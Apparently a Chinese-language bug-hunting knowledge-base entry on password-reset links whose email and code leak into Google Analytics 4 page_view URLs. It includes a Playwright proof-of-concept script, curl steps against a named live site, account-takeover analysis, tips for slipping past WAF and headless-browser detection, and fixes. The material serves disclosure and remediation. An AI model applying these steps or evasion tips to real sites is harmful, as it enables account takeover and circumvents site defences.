# 重置确认页能力型 URL（email+code）→ GA4 page_view 的 dl 参数外发

## 0. 漏洞形态
```
GET /en/password-recovery/confirm/?email=<victim_email>&code=<32位一次性重置码>
  → 200，渲染 input[name=new_password]
  → 前端 GA4 自动发：
     POST https://www.google-analytics.com/g/collect?v=2&tid=G-XXXXXXX&...&en=page_view
       &dl=https%3A%2F%2F<host>%2Fen%2Fpassword-recovery%2Fconfirm%2F%3Femail%3D<email>%26code%3D<code>
```
`dl` = document location。GA4 默认上报 `location.href`，于是 URL 里的**账号标识 + 重置凭据**被写进 Google Analytics 的第三方日志（可被 property 读权限者导出）。

## 1. 前置条件
- 目标重置确认页用 **GET + URL 查询串**承载 email 与一次性 code（能力型 URL）。
- 页面加载了 GA4/gtag（`googletagmanager.com/gtag/js?id=G-...`），且未对 `page_location` 做查询串剥离。
- 确认页对**有效 code** 渲染改密表单（无效码通常 302 回申请页，可作对照）。
- 需要一个自建账号 + 可控邮箱来取 code；**不要**用他人邮箱触发重置。
- 埋点是浏览器 JS 发出的 → 必须真实浏览器（Playwright/Selenium），curl/requests 抓不到。

## 2. 复现脚本（Playwright，通用）
```python
#!/usr/bin/env python3
# ga_reset_token_leak.py
# 用法: python3 ga_reset_token_leak.py <confirm_url> <proxy_or_empty> [wait_sec]
import sys, json, time, re
from urllib.parse import urlparse, parse_qs, unquote
from playwright.sync_api import sync_playwright

CONFIRM = sys.argv[1]                 # https://host/en/password-recovery/confirm/?email=..&code=..
PROXY   = sys.argv[2] if len(sys.argv) > 2 and sys.argv[2] else None
WAIT    = int(sys.argv[3]) if len(sys.argv) > 3 else 15
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

expected = urlparse(CONFIRM)
exp_q = parse_qs(expected.query)

reqs, hits = [], []
with sync_playwright() as p:
    b = p.chromium.launch(headless=True,
                          args=["--no-sandbox", "--disable-dev-shm-usage"])
    ctx = b.new_context(user_agent=UA, ignore_https_errors=True, locale="en-US",
                        proxy={"server": PROXY} if PROXY else None)
    page = ctx.new_page()

    def onreq(r):
        rec = {"url": r.url, "host": urlparse(r.url).netloc,
               "method": r.method, "post": (r.post_data or "")[:3000]}
        reqs.append(rec)
        if "google-analytics.com" in rec["host"] or "/g/collect" in rec["url"]:
            q = parse_qs(urlparse(r.url).query)
            dl = (q.get("dl") or [""])[0]
            if dl:
                d = urlparse(dl)
                dq = parse_qs(d.query)
                hit = {"tid": (q.get("tid") or [""])[0], "dl": dl,
                       "has_email": "email" in dq, "has_code": "code" in dq,
                       "dl_path": d.path}
                # 可选：与期望 URL 的 code 逐字比对
                if "code" in exp_q and "code" in dq:
                    hit["code_match"] = dq["code"][0] == exp_q["code"][0]
                hits.append(hit)
    page.on("request", onreq)

    resp = page.goto(CONFIRM, wait_until="domcontentloaded", timeout=90000)
    print("STATUS:", resp.status if resp else None, "URL:", page.url)
    print("HAS_PW_FORM:", page.locator("input[name=new_password]").count())
    time.sleep(WAIT)

    cookies = {c["name"]: c["value"][:40] for c in ctx.cookies()}
    print("GA_COOKIES:", {k: v for k, v in cookies.items() if k.startswith("_ga")})
    ctx.close(); b.close()

print("\n=== GA /g/collect hits ===")
for h in hits:
    print(json.dumps(h, ensure_ascii=False))
print("\nRESULT:", "VULN" if any(h["has_code"] and h["has_email"] for h in hits)
      else "NO-HIT（检查 CMP/等待时长/埋点是否加载/是否被拦截）")
json.dump(reqs, open("ga_capture_reqs.json", "w"), indent=1)
```

## 3. 从零取一个有效 code（以 quotex 为例，其他目标换触发接口）
```bash
# 1) 触发找回（自建账号）
curl -sS -X POST 'https://quotex.com/api/v1/recovery' \
  -H 'Content-Type: application/json' \
  -d '{"email":"<自建号>"}'
# → HTTP 200 {"result":{"session":"...","address":"https://market-quotex.pro/"},"errors":[]}

# 2) 读信拿 code（tempmail.plus 公共收件箱为例）
curl -sS 'https://tempmail.plus/api/mails?email=<自建号>&limit=20' -H 'Accept: application/json'
curl -sS 'https://tempmail.plus/api/mails/<mail_id>?email=<自建号>' -H 'Accept: application/json'
# 邮件主题 "Password recovery"，正文含 .../password-recovery/confirm/?email=...&code=<32位>

# 3) 打开确认页（无效码对照：应 302 回 /en/password-recovery）
curl -sS -o confirm.html -w '%{http_code}\n' \
  'https://quotex.com/en/password-recovery/confirm/?email=<urlencode>&code=<32位>'
grep -c 'name="new_password"' confirm.html   # >=1 即 code 有效
```

## 4. 判据（按硬度排序）
| 判据 | 观察点 | 本例实测 |
|---|---|---|
| GA4 dl 含 code | `POST www.google-analytics.com/g/collect?...&dl=<完整确认 URL>&en=page_view` | 命中；`parse_qs(dl)` 与确认页 URL 逐字一致 |
| 数据流一致性 | 页面 `gtag/js?id=G-...` 的 ID == collect 的 `tid` == `_ga_<ID>` cookie | 三者均为 G-L4T5GBPFHJ |
| 泄露源确认 | 同批其它第三方（gtm js、cloudflare beacon、unpkg）不含 email/code | 均不含 → 排除 Referer 外发 |
| 有效性对照 | 同一 URL 换无效 code → 302 回申请页、无表单 | 有效码 200 + 表单，说明泄露的是**活凭据** |

## 5. 影响与边界
- 拥有该 GA4 property（或 GA 账号）**读权限**者：可在 Google Analytics 后台按 URL 维度导出/检索所有点过重置链接的 `email + code`，在令牌有效期内访问确认页提交新密码 → 账号接管（若目标不要求二次验证）。
- 链式放大：同域名下任何「URL 带 token」的页面（魔法登录、邮箱验证、退订、邀请）都在同一数据流里，一并泄露。
- 真实攻击面取决于该 GA 账号的共享范围与保留期（GA4 默认保留 2/14 个月），不是「只有攻击者能拿到 URL」那么窄。
- 自证边界：本次只用自建号自证，未触碰他人数据。

## 6. 失败/误判排查
- 用 curl/requests 抓 → 看不到（埋点是 JS 发的）。
- 页面有同意管理（CMP）→ 先点同意再等埋点；等 15s 以上。
- 有广告拦截/无头指纹 → 用真实 UA、去掉自动化特征、必要时 headed+xvfb。
- 第三方请求存在但 dl 里没有 code → 页面在 beacon 前 `history.replaceState` 清了查询串，或把凭据搬到了 fragment/POST body；此时本结论不成立。
- 只看到 origin-only 的 Referer → 与查询参数泄露无关，别误判。
- 出口被 WAF/CF 挑战 → 只拿到 challenge 页；换住宅出口或真实浏览器通道。

## 7. 修复建议
- 重置凭据改放 POST body 或 HttpOnly Cookie 的一次性 session，不要出现在 URL。
- 埋点上报前剥离查询串（GTM 里覆写 `page_location` 为 origin+path，或用 GA4 的 `page_location` 参数清洗）。
- 确认页加 `Referrer-Policy: no-referrer`（本类泄露不经 Referer，但能减少二级外发）。
- 重置 token 短有效期 + 单次使用 + 改密后强制下线所有会话；对改密动作做二次确认（邮件/OTP）。

## 8. 同类条目
知识库 `wp-order-delivery-capability-url-query-leak-thirdparty-analy`（id 14111）是同一类「能力型 URL 经第三方埋点外发」的 Woocommerce 订单交付页打法，可对照其 CMP/多埋点排查表；本条差异是凭据直接是**账号重置令牌**，且外发通道为 GA4 原生 dl 参数。